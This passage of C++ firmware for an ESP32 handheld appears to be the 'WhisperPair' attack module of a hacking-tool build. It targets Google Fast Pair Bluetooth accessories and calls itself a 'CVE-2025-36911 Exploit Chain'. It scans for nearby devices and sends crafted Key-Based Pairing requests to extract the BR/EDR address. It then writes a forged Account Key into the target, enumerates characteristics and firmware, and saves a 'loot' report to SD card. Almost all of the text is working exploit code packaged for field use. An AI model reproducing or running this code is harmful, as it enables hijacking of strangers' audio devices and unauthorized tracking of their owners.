            char midStr[12];
            snprintf(midStr, sizeof(midStr), "0x%02X%02X%02X",
                     wpAtkResult.modelIdBytes[0], wpAtkResult.modelIdBytes[1],
                     wpAtkResult.modelIdBytes[2]);
            tft.print(midStr);
        } else {
            tft.setTextColor(HALEHOUND_GUNMETAL);
            char mhex[12];
            snprintf(mhex, sizeof(mhex), "0x%06X", d.modelId);
            tft.print(mhex);
        }
    }

    // Bottom navigation bar
    tft.drawLine(0, SCREEN_HEIGHT - 38, SCREEN_WIDTH, SCREEN_HEIGHT - 38, HALEHOUND_DARK);

    // SAVE button (left)
    tft.fillRoundRect(5, SCREEN_HEIGHT - 34, 70, 26, 4, HALEHOUND_DARK);
    tft.drawRoundRect(4, SCREEN_HEIGHT - 35, 72, 28, 4, HALEHOUND_MAGENTA);
    tft.drawBitmap(10, SCREEN_HEIGHT - 29, bitmap_icon_save, 16, 16, HALEHOUND_HOTPINK);
    tft.setTextColor(HALEHOUND_HOTPINK);
    tft.setCursor(30, SCREEN_HEIGHT - 25);
    tft.print("SAVE");

    // Page nav (right)
    tft.setTextColor(HALEHOUND_VIOLET);
    if (atkResultPage == 0) {
        tft.setCursor(SCREEN_WIDTH - 55, SCREEN_HEIGHT - 25);
        tft.print("1/2");
        tft.drawBitmap(SCREEN_WIDTH - 22, SCREEN_HEIGHT - 29, bitmap_icon_RIGHT, 16, 16, HALEHOUND_VIOLET);
    } else {
        tft.drawBitmap(SCREEN_WIDTH - 60, SCREEN_HEIGHT - 29, bitmap_icon_LEFT, 16, 16, HALEHOUND_VIOLET);
        tft.setCursor(SCREEN_WIDTH - 38, SCREEN_HEIGHT - 25);
        tft.print("2/2");
    }
}

// ─── SD Card Loot Save ──────────────────────────────────────────────────
static void wpSaveLoot() {
    if (wpProbeIdx < 0) return;
    FPDevice& d = wpDevs[wpProbeIdx];

    // Visual feedback — flash save button green immediately
    tft.fillRoundRect(5, SCREEN_HEIGHT - 34, 70, 26, 4, HALEHOUND_GREEN_OK);
    tft.setTextColor(TFT_BLACK);
    tft.setCursor(15, SCREEN_HEIGHT - 25);
    tft.print("SAVING");

    #if CYD_DEBUG
    Serial.printf("[WP-SAVE] wpSaveLoot called — heap: %u\n", ESP.getFreeHeap());
    #endif

    // Shut down BLE before SD access — BLE controller DMA/interrupts disrupt VSPI bus
    if (pWpClient) {
        if (pWpClient->isConnected()) pWpClient->disconnect();
        pWpClient = nullptr;
    }
    if (pWpScan) { pWpScan->stop(); pWpScan = nullptr; }
    BLEDevice::deinit(false);
    delay(100);

    spiDeselect();
    SPI.end();
    delay(10);
    SPI.begin(18, 19, 23);
    pinMode(SD_CS, OUTPUT);
    digitalWrite(SD_CS, HIGH);
    delay(10);

    if (!SD.begin(SD_CS, SPI, 4000000)) {
        SPI.end();
        delay(50);
        SPI.begin(18, 19, 23);
        if (!SD.begin(SD_CS, SPI, 4000000)) {
            #if CYD_DEBUG
            Serial.printf("[WP-SAVE] SD FAILED — heap: %u\n", ESP.getFreeHeap());
            #endif
            tft.fillRect(5, SCREEN_HEIGHT - 55, SCREEN_WIDTH - 10, 14, HALEHOUND_BLACK);
            tft.setTextColor(HALEHOUND_RED);
            tft.setCursor(10, SCREEN_HEIGHT - 52);
            tft.print("SD card not found!");
            SD.end();
            return;
        }
    }

    if (!SD.exists("/wp_loot")) {
        SD.mkdir("/wp_loot");
    }

    char safeMac[18];
    strncpy(safeMac, d.addrStr, 17);
    safeMac[17] = '\0';
    for (int i = 0; i < 17; i++) {
        if (safeMac[i] == ':') safeMac[i] = '-';
    }

    char fname[48];
    snprintf(fname, sizeof(fname), "/wp_loot/%s_%lu.txt", safeMac, millis());

    File f = SD.open(fname, FILE_WRITE);
    if (!f) {
        tft.fillRect(5, SCREEN_HEIGHT - 55, SCREEN_WIDTH - 10, 14, HALEHOUND_BLACK);
        tft.setTextColor(HALEHOUND_RED);
        tft.setCursor(10, SCREEN_HEIGHT - 52);
        tft.print("File write failed!");
        SD.end();
        return;
    }

    f.println("========================================");
    f.println("  WHISPERPAIR ATTACK REPORT");
    f.println("  CVE-2025-36911 Exploit Chain");
    f.println("  HailCat Edition");
    f.println("========================================");
    f.println();
    f.printf("Target:  %s\n", d.name);
    f.printf("BLE MAC: %s\n", d.addrStr);
    f.printf("RSSI:    %d dBm\n", d.rssi);
    f.printf("Model:   0x%06X\n", d.modelId);
    f.println();

    if (wpAtkResult.hasBrEdr) {
        f.printf("BR/EDR Address: %02X:%02X:%02X:%02X:%02X:%02X\n",
                 wpAtkResult.brEdrAddr[0], wpAtkResult.brEdrAddr[1],
                 wpAtkResult.brEdrAddr[2], wpAtkResult.brEdrAddr[3],
                 wpAtkResult.brEdrAddr[4], wpAtkResult.brEdrAddr[5]);
    } else {
        f.println("BR/EDR Address: Not extracted");
    }
    f.println();

    f.println("-- Phase 1: KBP Exploit --");
    for (int s = 0; s < 4; s++) {
        const char* status = "N/A";
        if (wpAtkResult.strategyResults[s] == 2) status = "HIT";
        else if (wpAtkResult.strategyResults[s] == 1) status = "MISS";
        f.printf("  %s: %s\n", wpStrategies[s].name, status);
    }
    f.println();

    if (wpAtkResult.kbpRespLen > 0) {
        f.print("KBP Response: ");
        for (size_t i = 0; i < wpAtkResult.kbpRespLen; i++) {
            f.printf("%02X ", wpAtkResult.kbpResp[i]);
        }
        f.println();
    }
    f.println();

    f.println("-- Phase 2: Account Key --");
    if (wpAtkResult.acctKeyWritten) {
        f.print("  Key: ");
        for (int i = 0; i < 16; i++) {
            f.printf("%02X ", wpAtkResult.acctKey[i]);
        }
        f.println();
        f.println("  Status: INJECTED");
    } else {
        f.println("  Status: Not written");
    }
    f.println();

    f.println("-- Phase 3: Intel --");
    f.printf("  Passkey char: %s\n", wpAtkResult.hasPasskey ? "Found" : "Absent");
    f.printf("  AdditionalData: %s\n", wpAtkResult.hasAdditional ? "Found" : "Absent");
    if (wpAtkResult.hasModelId) {
        f.printf("  Model ID: 0x%02X%02X%02X\n",
                 wpAtkResult.modelIdBytes[0], wpAtkResult.modelIdBytes[1],
                 wpAtkResult.modelIdBytes[2]);
    }
    if (wpAtkResult.hasFirmware) {
        f.printf("  Firmware: %s\n", wpAtkResult.firmware);
    }
    f.println();
    f.println("========================================");

    f.close();
    SD.end();

    // Show save confirmation on screen
    tft.fillRect(5, SCREEN_HEIGHT - 55, SCREEN_WIDTH - 10, 14, HALEHOUND_BLACK);
    tft.setTextColor(HALEHOUND_GREEN_OK);
    tft.setCursor(10, SCREEN_HEIGHT - 52);
    tft.print("Saved: ");
    char shortName[28];
    snprintf(shortName, sizeof(shortName), "/wp_loot/%.18s", safeMac);
    tft.print(shortName);
}

// ─── Main Attack Orchestrator ───────────────────────────────────────────
static void wpRunAttack() {
    if (wpProbeIdx < 0 || wpProbeIdx >= wpCount) return;
    FPDevice& d = wpDevs[wpProbeIdx];

    inAttack = true;
    inResult = false;
    wpAtkLogCount = 0;
    memset(&wpAtkResult, 0, sizeof(wpAtkResult));
    wpAtkResult.strategyUsed = -1;

    // Draw attack UI
    tft.fillRect(0, 78, SCREEN_WIDTH, SCREEN_HEIGHT - 78, HALEHOUND_BLACK);
    tft.fillRect(0, 78, SCREEN_WIDTH, 16, HALEHOUND_DARK);
    tft.setTextColor(HALEHOUND_RED);
    tft.setCursor(5, 82);
    tft.print("ATTACKING: ");
    tft.setTextColor(HALEHOUND_HOTPINK);
    String atkName = String(d.name).substring(0, 16);
    tft.print(atkName);
    tft.drawLine(0, 94, SCREEN_WIDTH, 94, HALEHOUND_RED);

    if (pWpScan) pWpScan->stop();

    // Reuse the live GATT connection from probe if still up
    if (pWpClient && pWpClient->isConnected()) {
        wpAtkAddLog("Reusing probe link!", HALEHOUND_MAGENTA);
        wpDrawAtkLog();
    } else {
        // Connection dropped — full BLE reinit and reconnect
        wpAtkAddLog("Reconnecting...", HALEHOUND_HOTPINK);
        wpDrawAtkLog();

        if (pWpClient) { pWpClient = nullptr; }
        if (pWpScan) { pWpScan = nullptr; }
        BLEDevice::deinit(false);
        delay(300);

        releaseClassicBtMemory();
        BLEDevice::init("");
        delay(150);

        pWpScan = BLEDevice::getScan();
        if (pWpScan) {
            pWpScan->setActiveScan(true);
            pWpScan->setInterval(100);
            pWpScan->setWindow(99);
        }

        pWpClient = BLEDevice::createClient();
        if (!pWpClient) {
            wpAtkAddLog("Client create FAILED", HALEHOUND_RED);
            wpDrawAtkLog();
            delay(2000);
            inAttack = false;
            inResult = true;
            wpDrawResult();
            return;
        }

        BLEAddress addr(d.addrStr);
        bool connected = false;
        for (int attempt = 1; attempt <= 3 && !connected; attempt++) {
            if (attempt > 1) {
                char retryBuf[28];
                snprintf(retryBuf, sizeof(retryBuf), "Retry %d/3...", attempt);
                wpAtkAddLog(retryBuf, HALEHOUND_HOTPINK);
                wpDrawAtkLog();
                delay(500);
            }
            connected = pWpClient->connect(addr, d.addrType);
        }
        if (!connected) {
            wpAtkAddLog("Connection FAILED x3", HALEHOUND_RED);
            wpDrawAtkLog();
            delay(2000);
            inAttack = false;
            inResult = true;
            wpDrawResult();
            return;
        }

        wpAtkAddLog("Connected!", HALEHOUND_MAGENTA);
        wpDrawAtkLog();
    }

    // Find FP service
    wpAtkAddLog("Finding FP service...", HALEHOUND_HOTPINK);
    wpDrawAtkLog();

    BLERemoteService* pSvc = pWpClient->getService(wpFpUUID128);
    if (!pSvc) pSvc = pWpClient->getService(wpFpUUID16);

    if (!pSvc) {
        wpAtkAddLog("FP service NOT FOUND", HALEHOUND_RED);
        wpDrawAtkLog();
        pWpClient->disconnect();
        delay(2000);
        inAttack = false;
        inResult = true;
        wpDrawResult();
        return;
    }

    wpAtkAddLog("FP service found!", HALEHOUND_MAGENTA);
    wpDrawAtkLog();

    // Find KBP characteristic
    BLERemoteCharacteristic* pKbp = pSvc->getCharacteristic(wpKbpUUID);
    if (!pKbp) {
        wpAtkAddLog("KBP char NOT FOUND", HALEHOUND_RED);
        wpDrawAtkLog();
        pWpClient->disconnect();
        delay(2000);
        inAttack = false;
        inResult = true;
        wpDrawResult();
        return;
    }

    if (pKbp->canNotify()) {
        pKbp->registerForNotify(wpNotifyCb);
        delay(100);
    }

    wpAtkAddLog("KBP char ready", HALEHOUND_MAGENTA);
    wpDrawAtkLog();

    // Attack-phase UUIDs (stack locals to save DRAM)
    BLEUUID uuidPasskey("fe2c1235-8366-4814-8eb0-01de32100bea");
    BLEUUID uuidAcctKey("fe2c1236-8366-4814-8eb0-01de32100bea");
    BLEUUID uuidAdditional("fe2c1237-8366-4814-8eb0-01de32100bea");
    BLEUUID uuidModelId("fe2c1233-8366-4814-8eb0-01de32100bea");
    BLEUUID uuidDevInfo((uint16_t)0x180A);
    BLEUUID uuidFwRev((uint16_t)0x2A26);

    // ─── Phase 1: Multi-Strategy KBP Exploit ─────────────────────
    wpAtkAddLog("--- PHASE 1: KBP EXPLOIT ---", HALEHOUND_RED);
    wpDrawAtkLog();

    uint8_t addrBytes[6];
    sscanf(d.addrStr, "%hhx:%hhx:%hhx:%hhx:%hhx:%hhx",
           &addrBytes[0], &addrBytes[1], &addrBytes[2],
           &addrBytes[3], &addrBytes[4], &addrBytes[5]);

    for (int s = 0; s < 4; s++) {
        char logBuf[WP_ATK_LOG_WIDTH];
        snprintf(logBuf, sizeof(logBuf), "Strategy %d: %s", s + 1, wpStrategies[s].name);
        wpAtkAddLog(logBuf, HALEHOUND_HOTPINK);
        wpDrawAtkLog();

        uint8_t kbpReq[16];
        memset(kbpReq, 0, 16);
        kbpReq[0] = 0x00;  // KBP Request message type
        kbpReq[1] = wpStrategies[s].flags;
        memcpy(&kbpReq[4], addrBytes, 6);
        for (int i = 10; i < 16; i++) kbpReq[i] = (uint8_t)random(256);

        wpNotifRx = false;
        wpNotifLen = 0;

        if (pKbp->canWrite()) {
            pKbp->writeValue(kbpReq, 16, true);
        } else {
            pKbp->writeValue(kbpReq, 16, false);
        }

        unsigned long t0 = millis();
        while (millis() - t0 < 2000 && !wpNotifRx) {
            delay(50);
        }

        if (wpNotifRx) {
            wpAtkResult.strategyResults[s] = 2;
            snprintf(logBuf, sizeof(logBuf), "  RESPONSE! %d bytes", (int)wpNotifLen);
            wpAtkAddLog(logBuf, HALEHOUND_GREEN_OK);
            wpDrawAtkLog();

            if (wpAtkResult.strategyUsed < 0) {
                wpAtkResult.strategyUsed = s;
                memcpy(wpAtkResult.kbpResp, wpNotifData, wpNotifLen);
                wpAtkResult.kbpRespLen = wpNotifLen;

                if (wpNotifLen >= 7) {
                    memcpy(wpAtkResult.brEdrAddr, &wpNotifData[1], 6);
                    wpAtkResult.hasBrEdr = true;
                    char brStr[32];
                    snprintf(brStr, sizeof(brStr), "BR/EDR: %02X:%02X:%02X:%02X:%02X:%02X",
                             wpAtkResult.brEdrAddr[0], wpAtkResult.brEdrAddr[1],
                             wpAtkResult.brEdrAddr[2], wpAtkResult.brEdrAddr[3],
                             wpAtkResult.brEdrAddr[4], wpAtkResult.brEdrAddr[5]);
                    wpAtkAddLog(brStr, HALEHOUND_RED);
                    wpDrawAtkLog();
                }
            }
        } else {
            wpAtkResult.strategyResults[s] = 1;
            wpAtkAddLog("  No response", HALEHOUND_GUNMETAL);
            wpDrawAtkLog();
        }

        delay(300);
    }

    wpAtkResult.phase1Done = true;

    // ─── Phase 2: Account Key Injection ──────────────────────────
    wpAtkAddLog("--- PHASE 2: ACCT KEY ---", HALEHOUND_RED);
    wpDrawAtkLog();

    BLERemoteCharacteristic* pAcctKey = pSvc->getCharacteristic(uuidAcctKey);
    if (pAcctKey) {
        for (int i = 0; i < 16; i++) {
            wpAtkResult.acctKey[i] = (uint8_t)random(256);
        }

        wpAtkAddLog("Writing Account Key...", HALEHOUND_HOTPINK);
        wpDrawAtkLog();

        if (pAcctKey->canWrite()) {
            pAcctKey->writeValue(wpAtkResult.acctKey, 16, true);
        } else {
            pAcctKey->writeValue(wpAtkResult.acctKey, 16, false);
        }

        wpAtkResult.acctKeyWritten = true;
        wpAtkAddLog("Account Key INJECTED!", HALEHOUND_GREEN_OK);
        wpDrawAtkLog();
    } else {
        wpAtkAddLog("AcctKey char not found", HALEHOUND_GUNMETAL);
        wpDrawAtkLog();
    }

    wpAtkResult.phase2Done = true;

    // ─── Phase 3: Characteristic Enumeration ─────────────────────
    wpAtkAddLog("--- PHASE 3: INTEL ---", HALEHOUND_RED);
    wpDrawAtkLog();

    // Passkey char
    BLERemoteCharacteristic* pPk = pSvc->getCharacteristic(uuidPasskey);
    wpAtkResult.hasPasskey = (pPk != nullptr);
    wpAtkAddLog(pPk ? "Passkey char: FOUND" : "Passkey char: absent",
                pPk ? HALEHOUND_MAGENTA : HALEHOUND_GUNMETAL);
    wpDrawAtkLog();

    // Additional Data char
    BLERemoteCharacteristic* pAd = pSvc->getCharacteristic(uuidAdditional);
    wpAtkResult.hasAdditional = (pAd != nullptr);
    wpAtkAddLog(pAd ? "AdditionalData: FOUND" : "AdditionalData: absent",
                pAd ? HALEHOUND_MAGENTA : HALEHOUND_GUNMETAL);
    wpDrawAtkLog();

    // Model ID char
    BLERemoteCharacteristic* pMid = pSvc->getCharacteristic(uuidModelId);
    if (pMid && pMid->canRead()) {
        std::string mv = pMid->readValue();
        if (mv.length() >= 3) {
            memcpy(wpAtkResult.modelIdBytes, mv.data(), 3);
            wpAtkResult.hasModelId = true;
            char midStr[32];
            snprintf(midStr, sizeof(midStr), "Model ID: 0x%02X%02X%02X",
                     wpAtkResult.modelIdBytes[0], wpAtkResult.modelIdBytes[1],
                     wpAtkResult.modelIdBytes[2]);
            wpAtkAddLog(midStr, HALEHOUND_MAGENTA);
        } else {
            wpAtkAddLog("Model ID: short read", HALEHOUND_GUNMETAL);
        }
    } else {
        wpAtkAddLog("Model ID: not readable", HALEHOUND_GUNMETAL);
    }
    wpDrawAtkLog();

    // Firmware Revision (Device Info Service 0x180A, char 0x2A26)
    BLERemoteService* pDis = pWpClient->getService(uuidDevInfo);
    if (pDis) {
        BLERemoteCharacteristic* pFw = pDis->getCharacteristic(uuidFwRev);
        if (pFw && pFw->canRead()) {
            std::string fv = pFw->readValue();
            if (fv.length() > 0) {
                size_t copyLen = fv.length();
                if (copyLen > 19) copyLen = 19;
                memcpy(wpAtkResult.firmware, fv.data(), copyLen);
                wpAtkResult.firmware[copyLen] = '\0';
                wpAtkResult.hasFirmware = true;
                char fwStr[42];
                snprintf(fwStr, sizeof(fwStr), "FW: %.19s", wpAtkResult.firmware);
                wpAtkAddLog(fwStr, HALEHOUND_MAGENTA);
            }
        } else {
            wpAtkAddLog("FW Rev: not readable", HALEHOUND_GUNMETAL);
        }
    } else {
        wpAtkAddLog("DevInfo svc: absent", HALEHOUND_GUNMETAL);
    }
    wpDrawAtkLog();

    wpAtkResult.phase3Done = true;

    // Disconnect
    pWpClient->disconnect();

    wpAtkAddLog("=== ATTACK COMPLETE ===", HALEHOUND_RED);
    wpDrawAtkLog();
    delay(1500);

    inAttack = false;
    inAttackResult = true;
    inResult = true;       // MUST be true so loop() reaches the inAttackResult branch
    atkResultPage = 0;
    wpDrawAttackReport();
}

// ─── Public Interface ────────────────────────────────────────────────────
void setup() {
    if (wpInit) return;

    #if CYD_DEBUG
    Serial.println("[WP] WhisperPair Scanner initializing...");
    #endif

    tft.fillScreen(HALEHOUND_BLACK);
    drawStatusBar();
    wpDrawHeader();

    // Tear down WiFi before BLE init — frees radio + heap if WiFi was active
    WiFi.mode(WIFI_OFF);
    delay(50);

    releaseClassicBtMemory();
    BLEDevice::init("");
    delay(150);

    pWpScan = BLEDevice::getScan();
    if (!pWpScan) {
        Serial.println("[WP] getScan() returned NULL");
        wpExit = true;
        return;
    }

    pWpScan->setActiveScan(true);
    pWpScan->setInterval(100);
    pWpScan->setWindow(99);

    wpCount = 0;
    wpCurIdx = 0;
    wpListStart = 0;
    wpProbeIdx = -1;
    wpExit = false;
    inResult = false;
    pWpClient = nullptr;
    wpInit = true;

    wpDoScan();

    // Consume any lingering touch from menu selection — prevents
    // isBackButtonTapped() in .ino from immediately exiting
    waitForTouchRelease();

    #if CYD_DEBUG
    Serial.printf("[WP] Init complete — %d FP devices found\n", wpCount);
    #endif
}

void loop() {
    if (!wpInit) return;

    // Delegate to loot viewer when active
    if (inLootViewer) {
        WPLootViewer::loop();
        if (WPLootViewer::isExitRequested()) {
            WPLootViewer::cleanup();
            inLootViewer = false;
            waitForTouchRelease();   // Prevent back-tap from bleeding into WhisperPair
            tft.fillScreen(HALEHOUND_BLACK);
            drawStatusBar();
            wpDrawHeader();
            if (inAttackResult) {
                wpDrawAttackReport();
            } else {
                wpDrawList();
            }
        }
        return;
    }

    touchButtonsUpdate();

    // Icon bar touch handling
    static unsigned long lastTap = 0;
    if (millis() - lastTap > 200) {
        uint16_t tx, ty;
        if (getTouchPoint(&tx, &ty)) {
            if (ty >= 20 && ty <= 36) {
                if (tx >= 10 && tx < 26) {
                    // Back icon — waitForTouchRelease prevents double-fire
                    waitForTouchRelease();
                    if (inAttackResult) {
                        inAttackResult = false;
                        inResult = true;
                        tft.fillScreen(HALEHOUND_BLACK);
                        drawStatusBar();
                        wpDrawHeader();
                        wpDrawResult();
                    } else if (inResult) {
                        inResult = false;
                        tft.fillScreen(HALEHOUND_BLACK);
                        drawStatusBar();
                        wpDrawHeader();
                        wpDrawList();
                    } else {
                        wpExit = true;
                    }
                    lastTap = millis();
                    return;
                }
                else if (tx >= 96 && tx < 144) {
                    // Loot viewer icon — accessible from device list and attack result
                    if (!inAttack && (!inResult || inAttackResult)) {
                        inLootViewer = true;
                        WPLootViewer::setup();
                        lastTap = millis();
                        return;
                    }
                }
                else if (tx >= 210 && tx < 226) {
                    // Rescan icon
                    if (!inResult && !inAttackResult) {
                        wpDoScan();
                    }
                    lastTap = millis();
                    return;
                }
            }
        }
    }

    // Button handling
    if (buttonPressed(BTN_BACK) || buttonPressed(BTN_BOOT)) {
        if (inAttackResult) {
            inAttackResult = false;
            inResult = true;
            tft.fillScreen(HALEHOUND_BLACK);
            drawStatusBar();
            wpDrawHeader();
            wpDrawResult();
        } else if (inResult) {
            inResult = false;
            tft.fillScreen(HALEHOUND_BLACK);
            drawStatusBar();
            wpDrawHeader();
            wpDrawList();
        } else {
            wpExit = true;
        }
        return;
    }

    if (!inResult) {
        // Device list navigation
        if (buttonPressed(BTN_UP)) {
            if (wpCurIdx > 0) {
                wpCurIdx--;
                if (wpCurIdx < wpListStart) wpListStart--;
                wpDrawList();
            }
        }

        if (buttonPressed(BTN_DOWN)) {
            if (wpCurIdx < wpCount - 1) {
                wpCurIdx++;
                if (wpCurIdx >= wpListStart + WP_MAX_VISIBLE) wpListStart++;
                wpDrawList();
            }
        }

        if (buttonPressed(BTN_SELECT) || buttonPressed(BTN_RIGHT)) {
            if (wpCount > 0) {
                wpProbeDevice(wpCurIdx);
            } else {
                wpDoScan();
            }
        }

        if (buttonPressed(BTN_LEFT)) {
            wpDoScan();
        }

        // Touch to select device — list items draw at y=98 with WP_LINE_HEIGHT spacing
        int visCount = wpCount - wpListStart;
        if (visCount > WP_MAX_VISIBLE) visCount = WP_MAX_VISIBLE;
        int touched = getTouchedMenuItem(98, WP_LINE_HEIGHT, visCount);
        if (touched >= 0) {
            wpCurIdx = wpListStart + touched;
            wpDrawList();          // highlight before probe
            wpProbeDevice(wpCurIdx);
        }

        // Touch bottom bar area to rescan (no BTN_LEFT touch zone on CYD)
        {
            uint16_t bx, by;
            if (getTouchPoint(&bx, &by) && by >= SCREEN_HEIGHT - 18) {
                wpDoScan();
            }
        }
    } else if (inAttackResult) {
        // SAVE — BTN_DOWN zone (x=0-80,y=260-320) covers the save button perfectly
        if (buttonPressed(BTN_DOWN) || buttonPressed(BTN_SELECT)) {
            wpSaveLoot();
            waitForTouchRelease();
        }

        // Page nav — hardware buttons (DIV)
        if (buttonPressed(BTN_RIGHT)) {
            if (atkResultPage < 1) { atkResultPage++; wpDrawAttackReport(); }
        }
        if (buttonPressed(BTN_LEFT)) {
            if (atkResultPage > 0) { atkResultPage--; wpDrawAttackReport(); }
        }

        // Page nav — touch zone for bottom-right arrow area (CYD)
        {
            uint16_t px, py;
            if (getTouchPoint(&px, &py)) {
                if (px >= 160 && py >= SCREEN_HEIGHT - 38) {
                    atkResultPage = (atkResultPage == 0) ? 1 : 0;
                    waitForTouchRelease();
                    wpDrawAttackReport();
                }
            }
        }
    } else {
        // Result view — LEFT returns to list
        if (buttonPressed(BTN_LEFT)) {
            inResult = false;
            tft.fillScreen(HALEHOUND_BLACK);
            drawStatusBar();
            wpDrawHeader();
            wpDrawList();
        }

        // ATTACK button for vulnerable devices
        if (wpProbeIdx >= 0 && wpProbeIdx < wpCount) {
            FPDevice& rd = wpDevs[wpProbeIdx];
            if (rd.result == WPR_EXPOSED || rd.result == WPR_VULNERABLE) {
                if (buttonPressed(BTN_SELECT) || buttonPressed(BTN_RIGHT)) {
                    wpRunAttack();
                    return;
                }
                uint16_t atx, aty;
                if (getTouchPoint(&atx, &aty)) {
                    if (atx >= 140 && atx <= 232 && aty >= SCREEN_HEIGHT - 35 && aty <= SCREEN_HEIGHT - 7) {
                        waitForTouchRelease();
                        wpRunAttack();
                        return;
                    }
                }
            }
        }
    }
}

bool isExitRequested() { return wpExit; }

void cleanup() {
    if (inLootViewer) {
        WPLootViewer::cleanup();
        inLootViewer = false;
    }
    if (pWpClient) {
        pWpClient->disconnect();
        pWpClient = nullptr;  // deinit cleans up tracked clients
    }
    if (pWpScan) pWpScan->stop();
    BLEDevice::deinit(false);
    wpInit = false;
    wpExit = false;
    inResult = false;
    inAttack = false;
    inAttackResult = false;
    inLootViewer = false;
    wpAtkLogCount = 0;
    wpCount = 0;
    wpProbeIdx = -1;

    #if CYD_DEBUG
    Serial.println("[WP] Cleanup complete");
    #endif
}

}  // namespace WhisperPair
